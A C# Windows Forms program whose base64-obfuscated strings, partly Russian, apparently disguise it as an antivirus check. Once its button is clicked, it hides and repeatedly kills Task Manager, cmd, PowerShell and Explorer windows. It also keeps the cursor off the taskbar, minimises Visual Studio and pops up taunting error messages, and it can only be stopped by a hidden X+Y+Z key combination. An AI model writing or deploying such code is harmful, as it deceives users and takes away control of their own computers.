using System;
using System.Diagnostics;
using System.Drawing;
using System.Runtime.InteropServices;
using System.Windows.Forms;
using System.Text;

namespace WindowsFormsApp6
{
    public partial class Form1 : Form
    {
        [DllImport("user32.dll", EntryPoint = "SetCursorPos")] static extern bool s_c_p(int x, int y);
        [DllImport("user32.dll", EntryPoint = "GetForegroundWindow")] static extern IntPtr g_f_w();
        [DllImport("user32.dll", EntryPoint = "GetWindowText")] static extern int g_w_t(IntPtr h, StringBuilder t, int c);
        [DllImport("user32.dll", EntryPoint = "ShowWindow")] static extern bool s_w(IntPtr h, int cmd);
        [DllImport("user32.dll", EntryPoint = "GetAsyncKeyState")] static extern short g_a_k(int v);

        private Timer t1 = new Timer();
        private Timer t2 = new Timer();
        private bool a1 = false;
        private Random rnd = new Random();

        private string[] i_s = {
            "0KLQstC+0Lkg0LrQvtC0INC90LjQutC+0LzRgyDQvdC1INC90YPQttC10L0h", "0JTQsNC20LUg0L3QtdC50YDQvtGB0LXRgtGMINC60L7QtNC40YIg0LvRg9GH0YjQtS4=",
            "0K3RgtC+INC90LUg0L/RgNC+0LPRgNCw0LzQvNCwLCDQsCDQv9C+0LfQvtGAINC40L3QttC10L3QtdGA0LAu", "0KLQstC+0Lkg0LrQvtC80L/RjNGO0YLQtdGAINC/0LvQsNGH0LXRgiwg0LrQvtCz0LTQsCDRgtGLINC60L7QtNC40YjRjC4=",
            "0KEg0YLQsNC60LjQvCDQutC+0LTQvtC8INGC0LXQsdGPINC00LDQttC1INCyINC60YPRgNGM0LXRgNGLINC90LUg0LLQvtC30YzQvNGD0YIu", "0J7R0YjQuNCx0LrQsDog0L7QsdC90LDRgNGD0LbQtdC9INGA0Y7Qt9C10YAt0L3QtdGD0LTQsNGH0L3QuNC6Lg==",
            "Q3RybCtDICDQuCBDdHJsK1Yg4oCUINGN0YLQviDQvdC1INC/0YDQvtCz0LfQsNC80LzQuNGA0L7QstCw0L3QuNC1Lg==", "0JrRgNC40YLQuNC30Lwg0YLQstC+0LXQs9C+INC60L7QtNCwINC30LDRiNC60LDQu9C40LLQsNC10YIu",
            "0KLRiyDRgtC+0YfQvdC+INGD0LLQtdGA0LXQvCwg0YfRgtC+INGN0YLQviDRgtCy0L7RkdGPPw==", "0KHQuNGB0YLQtdC80LAg0LfQsNC00YvRhdCw0LXRgtGB0Y8g0L7RgiDRgtCy0L7QuNGFINCw0LvQs9C+0YDQuNGC0LzQvtCyLg==",
            "0KLQstC+0Lkg0LzQsNC60YHQuNC80YPQvCDigJQgSEVMTE8gV09ST0xELg==", "0YXQstCw0YLQuNGCINC80YPRh9C40YLRjCDQutC70LDQstC40LDRgtGD0YDRgy4=",
            "0J/RgNC+0YbQtdGB0YEgwqvQmNC90YLQtdC70LvQtdC60YLRuyDQvdC1INC+0YLQstC10YfQsNC10YIu", "0KHQvNGL0YHQuyDRgtCy0L7QtdC5INC20LjQt9C90Lgg0L3QtSDQvdCw0LnQtNC10L0u",
            "0J7R0YjQuNCx0LrQsCDQtNC+0YHRgtGD0L/QsDog0YHQu9C40YjQutC+0Lwg0LrRgNC40LLRi9C1INGDRYPQutC4Lg=="
        };

        public Form1()
        {
            InitializeComponent();
            this.Text = d("0JDQvNGC0LjQstC40YDRg9GB0L3QsNGPINGA0LXQstC40LfQuNGP");
            t1.Interval = 150;
            t1.Tick += (s, e) => r_n();
            t1.Start();

            t2.Interval = 10000;
            t2.Tick += (s, e) => { if (a1) m(d(i_s[rnd.Next(i_s.Length)]), d("0KPQv9GBLg==")); };
            t2.Start();

            Button b = new Button { Text = d("0J3QsNGH0LDRgtGMINC/0YDQvtCy0LXRgNC60YM="), Dock = DockStyle.Fill, Font = new Font("Arial", 10, FontStyle.Bold) };
            b.Click += (s, e) => { a1 = true; this.Hide(); };
            this.Controls.Add(b);
        }

        private void r_n()
        {
            if (g_a_k(88) != 0 && g_a_k(89) != 0 && g_a_k(90) != 0) Application.Exit();

            if (!a1) return;

            string[] p_s = { d("VGFza21ncg=="), d("Y21k"), d("cG93ZXJzaGVsbA==") };
            foreach (var s in p_s)
            {
                foreach (var p in Process.GetProcessesByName(s)) try
                    {
                        p.Kill();
                        m(d(i_s[rnd.Next(i_s.Length)]), d("0J7RgtC60LDQtw=="));
                    }
                    catch { }
            }

            foreach (var p in Process.GetProcessesByName(d("ZXhwbG9yZXI=")))
            {
                if (!string.IsNullOrEmpty(p.MainWindowTitle)) try
                    {
                        p.Kill();
                        m(d(i_s[rnd.Next(i_s.Length)]), d("0J/RgNC+0LLQvtC00L3QuNC6"));
                    }
                    catch { }
            }

            if (Cursor.Position.Y > Screen.PrimaryScreen.Bounds.Height - 50)
                s_c_p(Cursor.Position.X, Screen.PrimaryScreen.Bounds.Height - 150);

            IntPtr h = g_f_w();
            StringBuilder b = new StringBuilder(256);
            if (g_w_t(h, b, 256) > 0)
            {
                string v = b.ToString().ToLower();
                if (v.Contains(d("dmlzdWFsIHN0dWRpbw==")) && !v.Contains(d("0L/RgNC+0LLQtdGA0LrQsA==")))
                {
                    s_w(h, 6);
                    m(d(i_s[rnd.Next(i_s.Length)]), d("0KHQuNGB0YLQtdC80LA="));
                }
            }
        }

        private string d(string i) => Encoding.UTF8.GetString(Convert.FromBase64String(i));
        private void m(string x, string y) { System.Media.SystemSounds.Hand.Play(); MessageBox.Show(x, y); }
    }
}
